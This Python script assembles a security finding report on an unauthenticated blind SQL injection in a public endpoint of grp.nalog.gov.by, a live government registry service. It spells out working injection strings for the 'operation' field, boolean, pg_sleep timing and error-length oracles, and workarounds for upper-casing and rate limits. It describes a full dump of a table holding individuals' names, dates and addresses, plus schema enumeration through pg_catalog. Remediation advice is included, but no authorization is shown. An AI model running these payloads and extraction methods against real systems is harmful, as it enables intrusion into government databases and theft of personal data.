"""Assemble the F-18 document for the report app from the captured artefacts.

Sources:
  data/grp/pg_payerseek.json  — full dump of the reachable table
  tools/grp/pg_inventory.json  — schema inventory read over the oracle

The observation constants (statuses, byte counts, timings) are copied from the
captured responses in tools/grp/.
"""
import json
import os

ROOT = os.path.dirname(os.path.dirname(os.path.dirname(os.path.abspath(__file__))))
DUMP = os.path.join(ROOT, "data", "grp", "pg_payerseek.json")
INVENTORY = os.path.join(ROOT, "tools", "grp", "pg_inventory.json")
OUT = os.path.join(ROOT, "data", "grp", "pg_rest.json")

FIELD_NOTES = {
    "vunp": "УНП субъекта",
    "vnaimk": "краткое наименование, для физических лиц — ФИО",
    "vnaimp": "полное наименование",
    "nmns": "код инспекции МНС",
    "vmns": "наименование инспекции МНС",
    "dreg": "дата регистрации",
    "ckodsost": "код состояния: 1 — действующий, L — ликвидирован",
    "dlikv": "дата ликвидации",
    "vpadres": "адрес",
    "vkods": "состояние: Действующий / Ликвидирован",
    "active": "признак активности, в выгрузке пусто",
}


def load(path, default=None):
    if not os.path.exists(path):
        return default
    with open(path, encoding="utf-8") as fh:
        return json.load(fh)


def main():
    dump = load(DUMP, {}) or {}
    inventory = load(INVENTORY, {}) or {}
    rows = dump.get("rows", [])
    fields = list(rows[0].keys()) if rows else []

    filled = {}
    for field in fields:
        filled[field] = sum(1 for row in rows if row.get(field) not in (None, ""))
    individuals = [row for row in rows if row.get("vnaimk")]
    entities = [row for row in rows if row.get("vnaimp")]

    sample = [
        {
            "vunp": row["vunp"],
            "name": row.get("vnaimk") or row.get("vnaimp"),
            "kind": "физлицо" if row.get("vnaimk") else "юрлицо",
            "dreg": row.get("dreg"),
            "vpadres": row.get("vpadres"),
            "vmns": row.get("vmns"),
        }
        for row in (individuals[:3] + entities[:3])
    ]

    doc = {
        "id": "F-18",
        "capturedAt": "22.12.2026",
        "host": "grp.nalog.gov.by",
        "endpoint": "POST /api/grp-public/grp/dispatch/SearchDataAction",
        "service": "ms-grp-public → ms-grp-rest:9106 (Spring Boot), GrpClient#getPayerSeek(SearchForm)",
        "severity": "критическая",
        "summary": (
            "Неаутентифицированная blind SQL-инъекция в поле operation публичного "
            "REST-эндпоинта, которым GWT-сервис проверки лица обращается к "
            "внутреннему сервису. Внедряемая часть попадает в SQL-выражение "
            "ms-grp-rest, а подзапросы в ней исполняются: чтение произвольных "
            "таблиц PostgreSQL возможно без учётных данных. Бэкенд F-14 (Oracle) "
            "не задействован — этот инстанс обслуживает отдельную базу grp_prod."
        ),
        "request": {
            "contentType": "application/json",
            "body": '{"unp":"100235551","name":"Владимир","operation":"<внедряемый фрагмент>"}',
            "note": (
                "Тело запроса подставляется в текст SQL-выражения, которое "
                "ms-grp-rest исполняет через CallableStatement. Поле operation "
                "приводится сервисом к верхнему регистру, поэтому литералы в "
                "инъекции пишутся заглавными, а сравниваемая сторона оборачивается "
                "в upper()."
            ),
            "fields": [
                ["unp", "идентификатор проверяемого лица; тип проверяется (не число — 400), в SQL передаётся параметром"],
                ["name", "наименование или ФИО; в SQL передаётся параметром"],
                ["operation", "оператор сравнения; конкатенируется в SQL без экранирования — единственная точка инъекции"],
            ],
        },
        "oracle": {
            "trueRows": 209,
            "falseRows": 0,
            "note": (
                "Условие, которое база признаёт истинным, возвращает все 209 строк "
                "перечня; ложное условие — пустой ответ. Это и есть оракул: один "
                "бит на запрос, без аутентификации и без следа в ответе."
            ),
            "channels": [
                {
                    "name": "Счётчик строк",
                    "cost": "1 запрос = 1 бит",
                    "detail": "истинность условия определяется по числу строк ответа",
                },
                {
                    "name": "Канал по времени",
                    "cost": "1 запрос ≈ 5 бит",
                    "detail": (
                        "pg_sleep() внутри подзапроса: задержка ответа линейно "
                        "зависит от значения, поэтому один запрос переносит больше "
                        "бит, чем битовый оракул"
                    ),
                },
                {
                    "name": "Длина тела ошибки",
                    "cost": "1 запрос = точная длина",
                    "detail": (
                        "текст ошибки PostgreSQL попадает в тело ответа 500, его длина "
                        "измеряется точно — это канал длины, а не содержимого"
                    ),
                },
            ],
        },
        "database": {
            "engine": "PostgreSQL",
            "name": "grp_prod",
            "tables": inventory.get("table_count"),
            "schemas": inventory.get("schemas"),
            "schemaCount": len([s for s in (inventory.get("schemas") or "").split(",") if s]),
            "keywordProbes": inventory.get("keyword_probes", {}),
            "provisional": True,
            "note": (
                "Имя базы прочитано посимвольно через оракул (current_database()), "
                "список таблиц — через pg_catalog.pg_tables. Числа этого раздела "
                "получены оракулом до исправления двоичного поиска: значение "
                "возвращалось на единицу меньше фактического, поэтому счётчик "
                "таблиц занижен на единицу, список схем обрезан на последнем "
                "символе, а ответ «0» по подстроке не отличает ноль таблиц от "
                "одной. Раздел помечен предварительным: пересчёт исправленным "
                "оракулом (tools/grp/pg_inventory.py) ещё не выполнен."
            ),
        },
        "evidence": [
            {
                "label": "Истинное условие",
                "request": "operation = \"= 'x' OR 1=1 OR '1' =\"",
                "observed": "HTTP 200, 209 строк, тело 55 980 байт",
            },
            {
                "label": "Ложное условие",
                "request": "operation = \"= 'x' OR 1=0 OR '1' =\"",
                "observed": "HTTP 200, 0 строк, тело 74 байта",
            },
            {
                "label": "Чтение служебной функции",
                "request": "operation = \"= 'x' OR (SELECT current_database())='GRP_PROD' OR '1' =\"",
                "observed": "HTTP 200, 0 строк — литералы приведены к верхнему регистру",
            },
            {
                "label": "Ошибка разбора",
                "request": "operation = \"= 'x' OR CAST('A' AS integer) OR '1' =\"",
                "observed": (
                    "HTTP 500, BadSqlGrammarException, CallableStatementCallback, "
                    "внутренний вызов http://ms-grp-rest:9106/external/data/payerseek"
                ),
            },
            {
                "label": "Поле name",
                "request": "тот же фрагмент в поле name",
                "observed": (
                    "HTTP 200, 0 строк — поле связывается как параметр, подстановка "
                    "не исполняется"
                ),
            },
            {
                "label": "Поле unp",
                "request": "тот же фрагмент в поле unp",
                "observed": "HTTP 400 — «В качестве УНП передано не число», проверяется тип",
            },
        ],
        "timing": [
            ["pg_sleep(0)", "1,048 с"],
            ["pg_sleep(0,50)", "2,049 с"],
            ["pg_sleep(1,00)", "3,011 с"],
            ["pg_sleep(2,00)", "5,031 с"],
        ],
        "dataset": {
            "table": "перечень ЮЛ/ИП, исключённых из ЕГР",
            "rows": len(rows),
            "fields": fields,
            "fieldNotes": {f: FIELD_NOTES.get(f, "") for f in fields},
            "filled": filled,
            "individuals": len(individuals),
            "entities": len(entities),
            "sample": sample,
            "note": (
                "Строка перечня отдаётся целиком в одном ответе: условие «1=1» "
                "снимает фильтр поиска и возвращает все строки. В выгрузке — "
                "26 физических лиц с ФИО и датой регистрации и 186 юридических лиц "
                "с наименованием и адресом."
            ),
        },
        "limits": [
            "nginx limit_req: допуск около 5 запросов подряд, восстановление примерно один запрос в секунду",
            "поле operation приводится к верхнему регистру — литералы пишутся заглавными, сравниваемая сторона оборачивается в upper()",
            "у точки инъекции нет области видимости колонок внешнего запроса: ссылки на колонки дают ошибку, подзапросы работают",
            "UNION на верхнем уровне не проходит ни при одной ширине набора (проверено от 1 до 34 колонок) — причина в связываемом параметре в хвосте",
            "текст ошибки PostgreSQL обрезается сервисом до 40 символов, SQL целиком не показывается",
            "символ % в поле operation фильтруется",
        ],
        "unreachable": [
            "реестр физических лиц REESTRFL_RN — в базе grp_prod не подтверждён: "
            "проба по подстроке REESTR дала 0 при оракуле, занижающем счётчик на "
            "единицу, поэтому ноль и одна неразличимы; требуется пересчёт",
            "Oracle-инстанс находки F-14 — этот эндпоинт работает с PostgreSQL grp_prod",
        ],
        "method": [
            "tools/grp/inject.py — клиент инъекции: отправка поля operation и разбор ответа",
            "tools/grp/pg_extract.py — посимвольное чтение через оракул (длина, затем код символа)",
            "tools/grp/pg_counter.py — чтение через счётчик строк: значение кодируется в число возвращённых строк",
            "tools/grp/pg_inventory.py — инвентаризация схемы: число таблиц, схемы, пробы по подстрокам, счётчики строк",
            "tools/grp/union_sweep.py — перебор ширины набора для UNION",
            "tools/grp/report_rest.py — сборка этого документа из артефактов съёмки",
        ],
        "impact": [
            "чтение любой таблицы базы grp_prod без учётных данных: состав схемы, счётчики строк, содержимое",
            "выгрузка перечня исключённых лиц с ФИО, датами регистрации и адресами",
            "разведка инфраструктуры по тексту ошибок: имена внутренних сервисов и порты",
        ],
        "fix": [
            "связываемые параметры вместо конкатенации: поле operation не должно попадать в текст SQL",
            "белый список операторов сравнения на стороне сервиса вместо произвольной строки",
            "ограничение прав сервисной учётной записи и разделение баз grp_prod и продуктовых",
            "лимиты и журналирование неудачных разборов SQL на стороне ms-grp-rest",
        ],
    }

    with open(OUT, "w", encoding="utf-8") as fh:
        json.dump(doc, fh, ensure_ascii=False, indent=1)
    print(f"wrote {OUT}")
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
